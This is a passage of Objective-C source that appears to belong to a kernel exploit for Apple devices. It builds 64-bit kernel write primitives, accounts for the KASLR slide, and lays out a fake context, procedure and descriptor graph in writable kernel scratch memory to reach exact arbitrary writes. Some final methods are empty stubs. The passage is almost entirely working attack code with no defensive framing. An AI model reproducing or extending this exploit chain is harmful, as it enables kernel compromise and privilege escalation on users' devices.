        [self emit:[NSString stringWithFormat:
            @"write64_max issued target=%@ value=%@ transport=%@ elapsed_ms=%llu",
            Hex64(address), Hex64(value),
            h18Completed ? @"loaded" : @"post-store-reject",
            ElapsedMilliseconds(operationStart)]];
    }
    return YES;
}

- (BOOL)bootstrapWrite64AtAddress:(uint64_t)address
                            value:(uint64_t)value
                            error:(NSError **)error {
    return [self bootstrapWrite64AtAddress:address value:value
                            zeroLoadResult:NULL maxLoadResult:NULL
                                     error:error];
}

- (BOOL)bootstrapWrite64AtAddress:(uint64_t)address
                            value:(uint64_t)value
                   zeroLoadResult:(KRWModelLoadResult * _Nullable * _Nullable)zeroLoadResult
                    maxLoadResult:(KRWModelLoadResult * _Nullable * _Nullable)maxLoadResult
                            error:(NSError **)error {
    if (zeroLoadResult) *zeroLoadResult = nil;
    if (maxLoadResult) *maxLoadResult = nil;
    if (![self validateAlignedWriteAddress:address error:error]) return NO;
    if (![self zero64AtAddress:address loadResult:zeroLoadResult
                         error:error]) return NO;
    if (value == 0) return YES;
    if (![self write64MaxAtAddress:address value:value
                        loadResult:maxLoadResult error:error]) return NO;
    [self emit:[NSString stringWithFormat:
        @"bootstrap_write64 composed disposable=%@ value=%@",
        Hex64(address), Hex64(value)]];
    return YES;
}

#pragma mark - Exact write context

- (BOOL)prepareExactWriteScratchFromIndex:(NSUInteger)startIndex
                                    error:(NSError **)error {
    _exactScratchReady = NO;
    _exactDescriptorVectorNeedsRepair = YES;
    _readContextReady = NO;
    uint64_t scratchStart = mach_absolute_time();
    uint64_t scratchEnd = 0;
    uint64_t exactEnd = 0;
    uint64_t traceCounter = 0;
    uint64_t descriptorVectorStart = 0;
    uint64_t descriptorVectorEnd = 0;
    uint64_t bindSentinelVectorStart = 0;
    uint64_t bindSentinelVectorEnd = 0;
    uint64_t bindSentinelDescriptor = 0;
    uint64_t bindSentinelMetadata = 0;
    uint64_t bindSentinelMetadataEnd = 0;
    if (__builtin_add_overflow(self.scratchAddress, _profile->scratchSize,
                               &scratchEnd) ||
        __builtin_add_overflow(self.scratchAddress, kExactScratchEndOffset,
                               &exactEnd) ||
        __builtin_add_overflow(self.scratchAddress,
                               kExactDescriptorVectorOffset,
                               &descriptorVectorStart) ||
        __builtin_add_overflow(descriptorVectorStart,
                               kExactBindVectorCapacity * sizeof(uint64_t),
                               &descriptorVectorEnd) ||
        __builtin_add_overflow(self.scratchAddress,
                               kExactBindSentinelVectorOffset,
                               &bindSentinelVectorStart) ||
        __builtin_add_overflow(bindSentinelVectorStart,
                               kExactBindVectorCapacity * sizeof(uint64_t),
                               &bindSentinelVectorEnd) ||
        __builtin_add_overflow(self.scratchAddress,
                               kExactBindSentinelDescriptorOffset,
                               &bindSentinelDescriptor) ||
        __builtin_add_overflow(self.scratchAddress,
                               kExactBindSentinelMetadataOffset,
                               &bindSentinelMetadata) ||
        __builtin_add_overflow(bindSentinelMetadata, 0x58,
                               &bindSentinelMetadataEnd) ||
        __builtin_add_overflow(_profile->traceRingCounter, self.slide,
                               &traceCounter) ||
        exactEnd > scratchEnd ||
        descriptorVectorStart < self.scratchAddress ||
        descriptorVectorEnd > scratchEnd ||
        bindSentinelVectorStart < self.scratchAddress ||
        bindSentinelVectorEnd > bindSentinelDescriptor ||
        bindSentinelDescriptor + 0x78 > bindSentinelMetadata ||
        bindSentinelMetadataEnd >
            self.scratchAddress + kExactFakeProcedureOffset ||
        !IsCanonicalKernelAddress(traceCounter)) {
        return [self fail:@"exact-write graph exceeds pinned writable scratch"
                         code:28 error:error];
    }

    const uint64_t base = self.scratchAddress;
    const uint64_t context = base + kExactFakeContextOffset;
    const uint64_t stateVector = base + kExactStateVectorOffset;
    const uint64_t state = base + kExactStateOffset;
    const uint64_t procedure = base + kExactFakeProcedureOffset;
    const uint64_t descriptorVector = descriptorVectorStart;
    const uint64_t descriptor = base + kExactDescriptorOffset;
    const uint64_t bindDescriptorVector = bindSentinelVectorStart;
    const uint64_t bindDescriptor = bindSentinelDescriptor;
    const uint64_t bindMetadata = bindSentinelMetadata;
    const uint64_t metadataVector = base + kExactMetadataVectorOffset;
    const uint64_t metadata = base + kExactMetadataOffset;
    const uint64_t triples = base + kExactTriplesOffset;
    const uint64_t logVector = base + kExactLogVectorOffset;
    const uint64_t logBuffer = base + kExactLogBufferOffset;
    const uint64_t logRecordCapacity = 1;
    const uint64_t logBufferEnd =
        logBuffer + logRecordCapacity * kExactLogRecordSize;
    const BOOL h12NaturalZero = UsesH12NativeReadCarrier(_profile);

    typedef struct {
        uint64_t address;
        uint64_t value;
    } ExactScratchWrite;
    ExactScratchWrite writes[1056] = {0};
    NSUInteger count = 0;
#define EXACT_SCRATCH_WRITE(a, v) \
    do { writes[count++] = (ExactScratchWrite){(a), (v)}; } while (0)
    EXACT_SCRATCH_WRITE(context + 0xa0, stateVector);
    EXACT_SCRATCH_WRITE(context + 0xa8,
                        stateVector + kExactStateCount * sizeof(uint64_t));
    EXACT_SCRATCH_WRITE(context + 0xb0,
                        stateVector +
                            (kExactStateCount + 1) * sizeof(uint64_t));
    EXACT_SCRATCH_WRITE(context + 0x18, 0);
    EXACT_SCRATCH_WRITE(context + 0xd8, 1);
    for (NSUInteger i = 0; i < kExactStateCount; ++i) {
        const uint64_t laneState = state + i * kExactStateStride;
        EXACT_SCRATCH_WRITE(stateVector + i * sizeof(uint64_t), laneState);
        EXACT_SCRATCH_WRITE(laneState, 1);
        EXACT_SCRATCH_WRITE(laneState + 8, 0);
    }

    EXACT_SCRATCH_WRITE(procedure, 0);
    EXACT_SCRATCH_WRITE(procedure + 0x40, logVector);
    EXACT_SCRATCH_WRITE(procedure + 0x50, triples);
    EXACT_SCRATCH_WRITE(procedure + 0x58, triples + 0x18);
    EXACT_SCRATCH_WRITE(procedure + 0xa0, 0);
    EXACT_SCRATCH_WRITE(procedure + 0xa8, 0);
    EXACT_SCRATCH_WRITE(procedure + 0xb0, 0);
    EXACT_SCRATCH_WRITE(procedure + 0xb8, 0);
    EXACT_SCRATCH_WRITE(procedure + 0xc0, 0);
    EXACT_SCRATCH_WRITE(procedure + 0x100, descriptorVector);
    EXACT_SCRATCH_WRITE(procedure + 0x108, descriptorVector + 8);
    EXACT_SCRATCH_WRITE(procedure + 0x130, metadataVector);
    EXACT_SCRATCH_WRITE(procedure + 0x138, metadataVector + 8);
    EXACT_SCRATCH_WRITE(procedure + 0x148, 0);
    EXACT_SCRATCH_WRITE(procedure + 0x150, 0);
    EXACT_SCRATCH_WRITE(procedure + 0x1f0, 0);

    EXACT_SCRATCH_WRITE(descriptorVector, descriptor);
    EXACT_SCRATCH_WRITE(descriptor + 0x30, 2ULL << 16);
    EXACT_SCRATCH_WRITE(descriptor + 0x38, 0);
    EXACT_SCRATCH_WRITE(descriptor + 0x48, 0);
    EXACT_SCRATCH_WRITE(descriptor + 0x60, 0);
    EXACT_SCRATCH_WRITE(metadataVector, metadata);
    EXACT_SCRATCH_WRITE(metadata + 0x08, 0);
    EXACT_SCRATCH_WRITE(metadata + 0x48, 0);
    EXACT_SCRATCH_WRITE(metadata + 0x50, 0);
    EXACT_SCRATCH_WRITE(triples, 0);
    EXACT_SCRATCH_WRITE(triples + 8, 0);
    EXACT_SCRATCH_WRITE(triples + 0x10, 0);
    EXACT_SCRATCH_WRITE(logVector + 0x08, logBufferEnd);
    EXACT_SCRATCH_WRITE(logVector + 0x18, logBufferEnd);
    EXACT_SCRATCH_WRITE(logVector + 0x20, 0);
    EXACT_SCRATCH_WRITE(logVector + 0x28, 0);
    EXACT_SCRATCH_WRITE(logVector + 0x30, 0);
    EXACT_SCRATCH_WRITE(logVector + 0x38, 0);
    EXACT_SCRATCH_WRITE(logVector + 0x40, 0);
    EXACT_SCRATCH_WRITE(logVector + 0x48, 0x3f800000ULL);
    if (_profile->exactBindVectorOffset != 0) {
        for (NSUInteger i = 1; i < kExactBindVectorCapacity; ++i) {
            EXACT_SCRATCH_WRITE(descriptorVector + i * sizeof(uint64_t),
                                descriptor);
        }
        for (NSUInteger i = 0; i < kExactBindVectorCapacity; ++i) {
            EXACT_SCRATCH_WRITE(
                bindDescriptorVector + i * sizeof(uint64_t), bindDescriptor);
        }
        EXACT_SCRATCH_WRITE(procedure + _profile->exactBindVectorOffset,
                            bindDescriptorVector);
        EXACT_SCRATCH_WRITE(procedure + _profile->exactBindVectorOffset + 8,
                            bindDescriptorVector +
                                kExactBindVectorCapacity * sizeof(uint64_t));
        EXACT_SCRATCH_WRITE(bindDescriptor + 0x30, 2ULL << 16);
        EXACT_SCRATCH_WRITE(bindDescriptor + 0x38, 0);
        EXACT_SCRATCH_WRITE(bindDescriptor + 0x48, bindMetadata);
        EXACT_SCRATCH_WRITE(bindDescriptor + 0x60, 0);
        EXACT_SCRATCH_WRITE(bindMetadata + 0x08, 10ULL << 16);
        EXACT_SCRATCH_WRITE(bindMetadata + 0x48, 0);
        EXACT_SCRATCH_WRITE(bindMetadata + 0x50, 0);
    }
    for (NSUInteger i = startIndex; i < count; ++i) {
        if (_exactScratchFieldLimit != 0 &&
            _exactScratchNextIndex >= _exactScratchFieldLimit) {
            _exactScratchChunkIncomplete = YES;
            return YES;
        }
        if (![self write64MaxAtAddress:writes[i].address
                                 value:writes[i].value
                                 error:error]) {
            return NO;
        }
        ++_exactScratchNextIndex;
        if ((i & 7) == 7 && _bootstrapBufferedLogging) {
            [_transport flushBatchedJournal];
            [self flushTranscriptDurably];
        }
    }
    _exactScratchReady = YES;
    _exactDescriptorVectorNeedsRepair = NO;
    [self emit:[NSString stringWithFormat:
        @"EXACT_SCRATCH READY fields=%lu context=%@ elapsed_ms=%llu",
        (unsigned long)count, Hex64(context),
        ElapsedMilliseconds(scratchStart)]];
    return YES;
}

- (BOOL)write64ExactAtAddress:(uint64_t)address
                         value:(uint64_t)value
                         error:(NSError **)error {
    return NO;
}

- (BOOL)runProofWithError:(NSError **)error {
    return NO;
}

- (BOOL)runSocketMbufProbeKeepingCarrier:(BOOL)keepCarrier
                                  error:(NSError **)error {
    return NO;
}

- (BOOL)teardownWithError:(NSError **)error {
    return YES;
}

@end
